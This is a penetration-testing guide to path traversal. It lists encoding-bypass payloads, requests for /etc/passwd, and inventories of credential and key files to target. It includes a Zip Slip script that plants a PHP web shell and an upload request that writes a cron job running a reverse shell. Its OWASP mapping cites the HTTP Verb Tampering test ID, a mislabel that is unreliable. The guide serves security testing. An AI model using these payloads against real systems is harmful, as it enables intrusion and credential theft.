# Path Traversal

> **OWASP Mapping:** WSTG-INPV-03 — Testing for HTTP Verb Tampering
> **OWASP Top 10:** A01:2021 — Broken Access Control
> **CWE:** CWE-22
> **Detection Risk:** Medium
> **Impact Risk:** High

---

## Strategic Overview

Path traversal (also called directory traversal) vulnerabilities allow an attacker to access files and directories stored outside the intended directory by manipulating file path references. Using sequences like `../` (dot-dot-slash), an attacker can traverse the directory structure to read sensitive system files, application configuration, and potentially write to arbitrary locations.

While conceptually simple, path traversal remains one of the most common vulnerability classes because it appears in numerous contexts: file download endpoints, file upload filename handling, ZIP extraction, template rendering, static file serving, API endpoints, and any functionality that constructs file system paths from user input.

Path traversal differs from Local File Inclusion (LFI) in that LFI causes the server to execute or process the included file, while path traversal typically involves reading or downloading the file's raw contents. However, the traversal techniques themselves are identical and often overlap.

## Technical Deep-Dive

### Basic Path Traversal

**Standard traversal sequences:**

```
# Unix/Linux
../
../../
../../../
../../../../
../../../../../
../../../../../../

# Windows (both separators work)
..\
..\..\
..\..\..\
..%5c..%5c..%5c

# Sufficient depth to reach root from any subdirectory
../../../../../../../../../../../etc/passwd
..\..\..\..\..\..\..\..\..\..\windows\win.ini
```

**Testing in common contexts:**

```
# File download endpoint
GET /download?file=../../../etc/passwd HTTP/1.1

# Image/document retrieval
GET /images?path=../../../../../../etc/passwd HTTP/1.1

# API file access
GET /api/v1/files/../../../../etc/passwd HTTP/1.1

# Template/language selection
GET /page?template=../../../etc/passwd HTTP/1.1
```

### Encoding Bypass Techniques

**URL encoding (single):**

```
# ../ encoded
%2e%2e%2f
%2e%2e/
..%2f
%2e%2e%5c    (backslash)

# Full path encoded
%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd
```

**Double URL encoding:**

```
# ../ double encoded
%252e%252e%252f
..%252f
%252e%252e/

# Application decodes once, then framework decodes again
# First decode: %252e -> %2e
# Second decode: %2e -> .
```

**Unicode / UTF-8 overlong encoding:**

```
# Dot (.) as overlong UTF-8
%c0%2e        # Non-standard encoding of .
%c0%ae        # Overlong encoding of .

# Slash (/) as overlong UTF-8
%c0%af        # Overlong encoding of /
%c1%9c        # Overlong encoding of \

# Full traversal with overlong encoding
%c0%ae%c0%ae/%c0%ae%c0%ae/%c0%ae%c0%ae/etc/passwd
```

**16-bit Unicode encoding (IIS):**

```
..%u2215    # Unicode fraction slash
..%u2216    # Unicode set minus (backslash-like)
%uff0e%uff0e%u2215    # Fullwidth dots + fraction slash
```

**Mixed encoding:**

```
..%c0%af         # .. + overlong /
%2e%2e%c0%af     # encoded .. + overlong /
..%ef%bc%8f      # .. + fullwidth /
```

### OS-Specific Target Files

**Linux/Unix high-value files:**

```
# System information
/etc/passwd                          # User accounts
/etc/shadow                          # Password hashes (requires root)
/etc/group                           # Group memberships
/etc/hostname                        # System hostname
/etc/hosts                           # Host mappings
/etc/resolv.conf                     # DNS configuration
/etc/crontab                         # Scheduled tasks
/proc/version                        # Kernel version
/proc/cmdline                        # Boot parameters
/proc/self/environ                   # Environment variables

# Web server configuration
/etc/apache2/apache2.conf
/etc/apache2/sites-enabled/000-default.conf
/etc/nginx/nginx.conf
/etc/nginx/sites-enabled/default
/opt/tomcat/conf/server.xml
/opt/tomcat/conf/tomcat-users.xml

# Application secrets
/var/www/html/.env                   # Environment variables / secrets
/var/www/html/config.php
/var/www/html/wp-config.php          # WordPress
/var/www/html/configuration.php      # Joomla
/var/www/html/settings.py            # Django

# SSH keys
/root/.ssh/id_rsa
/root/.ssh/authorized_keys
/home/[user]/.ssh/id_rsa

# Process information
/proc/self/fd/[0-9]*                 # Open file descriptors
/proc/self/cmdline                   # Command line
/proc/self/maps                      # Memory mappings
/proc/self/status                    # Process status
/proc/[PID]/environ                  # Other process environment
```

**Windows high-value files:**

```
# System files
C:\Windows\win.ini
C:\Windows\System32\drivers\etc\hosts
C:\Windows\System32\config\SAM       # Local account hashes
C:\Windows\System32\config\SYSTEM
C:\Windows\debug\NetSetup.log
C:\Windows\repair\SAM

# Web server configuration
C:\inetpub\wwwroot\web.config
C:\inetpub\logs\LogFiles\W3SVC1\u_ex*.log
C:\xampp\apache\conf\httpd.conf
C:\xampp\php\php.ini
C:\xampp\passwords.txt

# Application configuration
C:\Users\[user]\.aws\credentials
C:\Users\[user]\.azure\accessTokens.json
```

### Path Traversal in Different Contexts

**File download endpoints:**

```
# Direct file parameter
GET /download?file=../../../etc/passwd
GET /export?path=../../../etc/passwd
GET /getfile?name=../../../etc/passwd

# Encoded in path segments
GET /files/../../../etc/passwd
GET /static/../../../etc/passwd

# POST request
POST /api/download HTTP/1.1
Content-Type: application/json
{"filename": "../../../etc/passwd"}
```

**File upload filename manipulation:**

```http
POST /upload HTTP/1.1
Content-Type: multipart/form-data; boundary=----Boundary

------Boundary
Content-Disposition: form-data; name="file"; filename="../../../tmp/cron.d/evil"
Content-Type: application/octet-stream

* * * * * root /tmp/reverse_shell.sh
------Boundary--
```

**ZIP extraction (Zip Slip — CVE-2018-1002200):**

```python
# Create a malicious ZIP with path traversal in filenames
import zipfile

with zipfile.ZipFile('evil.zip', 'w') as zf:
    # File will be extracted to ../../shell.php relative to extraction dir
    zf.writestr('../../var/www/html/shell.php',
                '<?php system($_GET["cmd"]); ?>')
    # Include a normal file so the ZIP looks legitimate
    zf.writestr('readme.txt', 'Legitimate file')

# When the server extracts this ZIP, it writes shell.php
# outside the intended extraction directory
```

**Zip Slip in Java:**

```java
// Vulnerable extraction code — does not check entry name
ZipInputStream zis = new ZipInputStream(new FileInputStream(zipFile));
ZipEntry entry;
while ((entry = zis.getNextEntry()) != null) {
    // VULNERABLE: entry.getName() could be "../../evil.txt"
    File file = new File(destDir, entry.getName());
    FileOutputStream fos = new FileOutputStream(file);
    // ... write file contents
}
```

**API path traversal:**

```
# REST API path parameters
GET /api/v1/users/../../../etc/passwd
GET /api/v1/files/%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd

# GraphQL file operations
{"query": "{ readFile(path: \"../../../etc/passwd\") }"}

# Using path normalization differences between proxy and backend
GET /api/v1/safe/../../../etc/passwd
# Proxy sees /api/v1/safe/../../../etc/passwd (allowed)
# Backend resolves to /etc/passwd
```

### Absolute Path Testing

Sometimes traversal is not needed — the application may accept absolute paths:

```
?file=/etc/passwd
?file=C:\Windows\win.ini
?path=/var/www/html/config.php

# This works when the application does not prepend a base directory
# or when the path validation only checks for ../
```

### Path Normalization Exploits

Different components in the stack may normalize paths differently:

```
# Spring Boot / Tomcat path normalization
/api/v1/..;/admin/config          # ;  treated as path parameter delimiter
/api/v1/..%3b/admin/config        # URL encoded semicolon

# Nginx / Apache path confusion
/static/../../../../../etc/passwd  # May bypass proxy ACLs

# Node.js path handling
/api/v1/..%00/../../etc/passwd    # Null byte in path

# IIS path handling
/api/v1/..%5c..%5c..%5cetc/passwd  # Backslash handling
/api/v1/..%255c..%255c/windows/win.ini  # Double encoded backslash
```

### Interesting Framework-Specific Files

```
# Django
settings.py                # Database creds, SECRET_KEY
db.sqlite3                 # SQLite database

# Laravel
.env                       # All configuration
storage/logs/laravel.log   # Application logs

# Node.js / Express
.env
package.json               # Dependencies
node_modules/              # (usually too large, target specific packages)

# Spring Boot
application.properties
application.yml
META-INF/MANIFEST.MF

# Ruby on Rails
config/database.yml
config/secrets.yml
config/master.key

# ASP.NET
web.config
appsettings.json
connectionstrings.config
```

### Burp Suite Methodology

1. **Intruder with traversal wordlists:** Use SecLists path traversal wordlists. Set the payload position on the filename/path parameter. Use grep match for known file contents ("root:", "[extensions]", etc.).
2. **Scanner path traversal checks:** Burp Scanner automatically tests file parameters for traversal. Review "File path traversal" findings.
3. **Manual testing in Repeater:** Test encoding variants, different traversal depths, and OS-specific paths systematically.
4. **Active scan specific insertions points:** Right-click on requests with file-related parameters and run active scan focused on those parameters.

### Testing Methodology

```
Step 1: Identify parameters that reference files
        (file=, path=, template=, page=, doc=, folder=, etc.)

Step 2: Test basic traversal
        ../../../etc/passwd (Linux)
        ..\..\..\windows\win.ini (Windows)

Step 3: If blocked, try encoding bypass
        %2e%2e%2f, %252e%252e%252f, %c0%ae%c0%ae/

Step 4: Try filter bypass
        ....//....//etc/passwd (double traversal)
        ..;/..;/etc/passwd (path parameter trick)

Step 5: Try absolute path
        /etc/passwd (without traversal)

Step 6: Try null byte (older systems)
        ../../../etc/passwd%00.png

Step 7: Identify interesting files based on OS and technology
        Read /etc/passwd to confirm, then target config files
```

## Detection & Mitigation Awareness

**Common defenses:**

- Stripping or rejecting `../` sequences (bypassable with encoding or double traversal)
- Canonicalization followed by prefix validation (checking resolved path starts with allowed directory)
- Allowlist of permitted filenames (strongest defense)
- Chroot/sandboxing (limits accessible filesystem)
- WAF rules for traversal patterns (bypassable with encoding)

**Detection indicators:**

- `../` or encoded variants in HTTP parameters
- Access to sensitive system files in web server logs
- Repeated requests with incrementing traversal depth
- Error messages revealing file system paths

## Cross-References

- [File Inclusion](file-inclusion.md) — LFI extends path traversal with file execution capabilities
- [File Upload](file-upload.md) — path traversal in upload filenames for arbitrary file write
- [SSRF](ssrf.md) — file:// protocol for local file reading via SSRF

## References

- OWASP Testing Guide: WSTG-INPV-03
- PortSwigger Web Security Academy: Directory Traversal
- CWE-22: Improper Limitation of a Pathname to a Restricted Directory
- Zip Slip Vulnerability: https://snyk.io/research/zip-slip-vulnerability
- SecLists Path Traversal Payloads: https://github.com/danielmiessler/SecLists/tree/master/Fuzzing/LFI
